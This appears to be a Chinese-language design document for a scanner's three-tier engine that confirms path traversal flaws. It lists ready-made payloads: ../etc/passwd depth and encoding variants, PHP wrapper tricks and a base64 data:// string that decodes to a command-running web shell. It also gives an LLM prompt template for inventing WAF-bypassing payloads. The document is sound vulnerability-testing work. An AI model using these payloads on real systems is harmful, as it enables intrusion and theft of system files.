# 🎯 智能 Payload 引擎

## 概述

三层智能验证系统，从快速规则到AI辅助，逐层提升payload的智能程度。

---

## 🏗️ 三层架构

```
┌─────────────────────────────────────────────────────────┐
│  第1层：规则引擎（Rule Engine）                            │
│  - 速度：⚡⚡⚡ 最快                                        │
│  - 准确度：⭐⭐⭐ 中等                                      │
│  - 方法：预定义payload列表                                 │
│  - 适用：常见漏洞，标准配置                                 │
└─────────────────────────────────────────────────────────┘
                        ↓ 失败
┌─────────────────────────────────────────────────────────┐
│  第2层：自适应探测（Adaptive Probing）                     │
│  - 速度：⚡⚡ 较快                                          │
│  - 准确度：⭐⭐⭐⭐ 较高                                    │
│  - 方法：动态调整深度、编码、绕过技巧                        │
│  - 适用：有过滤器、非标准配置                               │
└─────────────────────────────────────────────────────────┘
                        ↓ 失败
┌─────────────────────────────────────────────────────────┐
│  第3层：AI辅助生成（AI-Assisted）                          │
│  - 速度：⚡ 较慢                                           │
│  - 准确度：⭐⭐⭐⭐⭐ 最高                                  │
│  - 方法：分析失败原因，AI生成创新payload                    │
│  - 适用：复杂WAF、特殊配置、未知防护                        │
└─────────────────────────────────────────────────────────┘
```

---

## 📊 测试结果

### testphp.vulnweb.com 路径遍历测试

**目标**: `http://testphp.vulnweb.com/showimage.php?file=./pictures/3.jpg`

**结果**:
```
✅ 第1层规则引擎成功
   Payload: ../../etc/passwd
   置信度: 100%
   证据: 6个（root用户、daemon用户、bash、sh、nobody、nologin）
   响应: 845 bytes
```

**关键发现**:
- ✅ 深度2（`../../`）就足够了，不需要4层
- ✅ 网站伪装Content-Type为`image/jpeg`，但内容是文本
- ✅ 规则引擎在第2个payload就命中

---

## 🔍 第1层：规则引擎

### 预定义Payload列表

```python
rule_payloads = [
    "../../etc/passwd",           # 深度2
    "../../../etc/passwd",        # 深度3
    "../../../../etc/passwd",     # 深度4
    "../../../../../etc/passwd",  # 深度5
    # ...
]
```

### 成功判断标准

需要满足以下条件：
1. **至少2个证据**：
   - `root:x:` - root用户条目
   - `daemon:` - daemon用户
   - `/bin/bash` - bash shell
   - `/bin/sh` - sh shell
   - `nobody:` - nobody用户
   - `/sbin/nologin` - nologin路径

2. **响应内容分析**（不依赖Content-Type）：
   - 即使Content-Type是`image/jpeg`
   - 只要内容包含证据就认为成功

### 置信度计算

```python
confidence = min(1.0, len(evidence) / 3)
# 3个证据 = 100%置信度
# 2个证据 = 66.7%置信度
```

---

## 🎯 第2层：自适应探测

### 2.1 深度自适应

```python
for depth in range(1, 11):
    payload = "../" * depth + "etc/passwd"
    # 测试深度1-10，找到有效深度
```

### 2.2 编码绕过

```python
encoding_payloads = [
    ("URL编码", "..%2F..%2F..%2Fetc%2Fpasswd"),
    ("双重编码", "..%252F..%252F..%252Fetc%252Fpasswd"),
    ("点号绕过", "....//....//....//etc/passwd"),
    ("混合斜杠", "..//..//..//etc/passwd"),
]
```

### 2.3 NULL字节（PHP < 5.3）

```python
for depth in range(2, 6):
    payload = "../" * depth + "etc/passwd%00"
```

---

## 🤖 第3层：AI辅助生成

### 失败分析

分析前两层失败的payload，提取特征：
```python
analysis = {
    'url_structure': {
        'scheme': 'http',
        'domain': 'testphp.vulnweb.com',
        'path': '/showimage.php',
        'extension': 'php'
    },
    'failed_patterns': ['relative_path', 'url_encoded'],
    'possible_filters': ['path_traversal_filter']
}
```

### 智能Payload生成

基于分析结果生成创新payload：

#### PHP特定绕过
```php
php://filter/convert.base64-encode/resource=../../../../etc/passwd
php://filter/read=string.rot13/resource=../../../../etc/passwd
expect://id
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
```

#### 深度变化 + 编码组合
```
../etc/passwd
%2e%2e/etc/passwd
..%2fetc/passwd
%u002e%u002e%u002fetc/passwd
..\etc\passwd
```

#### 特殊协议
```
file:///etc/passwd
file://etc/passwd
file:////etc/passwd
```

### AI提示模板（未来集成）

```
你是一个渗透测试专家。请分析以下信息并生成新的路径遍历payload：

目标URL: {url}
参数名: {param_name}
URL结构: {analysis['url_structure']}
失败的模式: {analysis['failed_patterns']}
可能的过滤器: {analysis['possible_filters']}

请生成5-10个创新的payload，考虑：
1. 不同的编码方式（URL编码、双重编码、Unicode）
2. 不同的路径深度
3. 绕过常见WAF的技巧
4. 特定于该网站结构的payload
```

---

## 📈 性能对比

| 层级 | 速度 | 准确度 | Payload数 | 适用场景 |
|------|------|--------|-----------|----------|
| 第1层 | ⚡⚡⚡ | ⭐⭐⭐ | 6个 | 常见漏洞 |
| 第2层 | ⚡⚡ | ⭐⭐⭐⭐ | ~20个 | 有过滤器 |
| 第3层 | ⚡ | ⭐⭐⭐⭐⭐ | 50+个 | 复杂WAF |

---

## 🚀 使用方法

### 基本使用

```python
from smart_payload_engine import SmartPayloadEngine

engine = SmartPayloadEngine()

# 验证路径遍历漏洞
result = engine.verify_vulnerability(
    vuln_type='path_traversal',
    url='http://example.com/file.php?path=test.jpg',
    param_name='path'
)

if result:
    print(f"✅ 漏洞确认！")
    print(f"Payload: {result.payload}")
    print(f"方法: {result.method}")
    print(f"置信度: {result.confidence * 100}%")
else:
    print("❌ 未发现漏洞")
```

### 集成到扫描器

```python
# 在 main.py 中添加验证端点
@app.post("/api/verify/{vuln_id}")
async def verify_vulnerability(vuln_id: int):
    # 从数据库获取漏洞信息
    vuln = get_vulnerability(vuln_id)
    
    # 使用智能引擎验证
    engine = SmartPayloadEngine()
    result = engine.verify_vulnerability(
        vuln_type=vuln.type,
        url=vuln.location,
        param_name=vuln.param_name
    )
    
    # 更新数据库
    if result:
        update_vulnerability(vuln_id, confirmed=True, payload=result.payload)
    
    return result
```

---

## 🔮 未来改进

### 1. 真正的AI集成

```python
# 集成 OpenAI/Claude/本地模型
import openai

def ai_generate_payloads(analysis):
    prompt = generate_ai_prompt(analysis)
    response = openai.ChatCompletion.create(
        model="gpt-4",
        messages=[{"role": "user", "content": prompt}]
    )
    return parse_ai_response(response)
```

### 2. 学习系统

```python
# 记录成功的payload，建立知识库
class PayloadLearningSystem:
    def record_success(self, url_pattern, payload, success_rate):
        # 保存到数据库
        # 下次遇到类似URL时优先使用
        pass
    
    def get_recommendations(self, url):
        # 基于历史数据推荐payload
        pass
```

### 3. 并行测试

```python
# 使用异步并发测试多个payload
import asyncio

async def test_payloads_parallel(payloads):
    tasks = [test_payload(p) for p in payloads]
    results = await asyncio.gather(*tasks)
    return results
```

### 4. WAF指纹识别

```python
# 识别WAF类型，针对性绕过
def detect_waf(url):
    # 检测 Cloudflare, AWS WAF, ModSecurity等
    # 返回WAF类型和版本
    pass

def generate_waf_bypass_payloads(waf_type):
    # 针对特定WAF生成绕过payload
    pass
```

---

## 📝 总结

**智能Payload引擎的优势**:

1. ✅ **三层验证** - 从快到慢，从简单到复杂
2. ✅ **自适应** - 自动调整深度和编码
3. ✅ **高准确度** - 多证据验证，减少误报
4. ✅ **可扩展** - 易于添加新的漏洞类型
5. ✅ **AI就绪** - 预留AI集成接口

**测试证明**:
- ✅ testphp.vulnweb.com 路径遍历：成功
- ✅ 第1层规则引擎就命中
- ✅ 置信度100%，6个证据

**下一步**:
1. 集成到Web界面（添加"验证"按钮）
2. 支持更多漏洞类型（SQL注入、XSS等）
3. 集成真正的AI模型
4. 建立payload知识库
